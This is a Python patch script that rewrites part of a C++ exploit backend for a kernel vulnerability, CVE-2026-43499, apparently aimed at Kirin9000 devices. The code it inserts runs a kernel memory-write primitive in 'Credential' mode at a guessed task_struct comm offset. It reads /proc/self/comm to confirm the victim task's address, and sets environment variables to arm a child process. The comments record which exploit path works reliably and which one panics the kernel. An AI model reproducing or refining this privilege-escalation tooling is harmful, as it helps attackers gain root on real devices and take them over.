#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Turn GLK_TASK_PROBE into a task-address validator that uses the *value* arm
(the one that now lands reliably) instead of the leaf arm (which panics):

  write 0xffffff8001234567 at child_task + comm_off, then ask the victim for
  /proc/self/comm.  comm_len 15 => the address is not the victim's (write went
  elsewhere); anything else => child_task really is the victim and the comm
  offset is right.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

a = s.index('            char tbuf[24];')
b = s.index('            if (!probe_comm) {')
NEW = '''            char tbuf[24];
            char vbuf[24];
            (void) snprintf(tbuf, sizeof(tbuf), "%zx", comm_target);
            (void) snprintf(vbuf, sizeof(vbuf), "%zx",
                            static_cast<size_t>(0xffffff8001234567ULL));
            (void) setenv("GLK_ARM_CHILD", "1", 1);
            (void) setenv("GLK_TARGET_RAW", tbuf, 1);
            (void) setenv("GLK_PARENT_RAW", vbuf, 1);
            const memory::WriteRequest probe = memory::WriteRequest::make(
                comm_target, memory::WriteMode::Credential, 0);
            for (uint32_t attempt = 1; attempt <= 2; attempt++) {
                pr_info("PROBE comm target=0x%016zx value=%s attempt %u/2\\n",
                        comm_target, vbuf, attempt);
                (void) Cve2026_43499Policy::template attack_write<M>(
                    session, probe, "PROBE: comm value write");
                support::discard_prebuilt_page();
            }
            (void) unsetenv("GLK_ARM_CHILD");
            (void) unsetenv("GLK_TARGET_RAW");
            (void) unsetenv("GLK_PARENT_RAW");
'''
s = s[:a] + NEW + s[b:]
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('probe now uses the value arm')
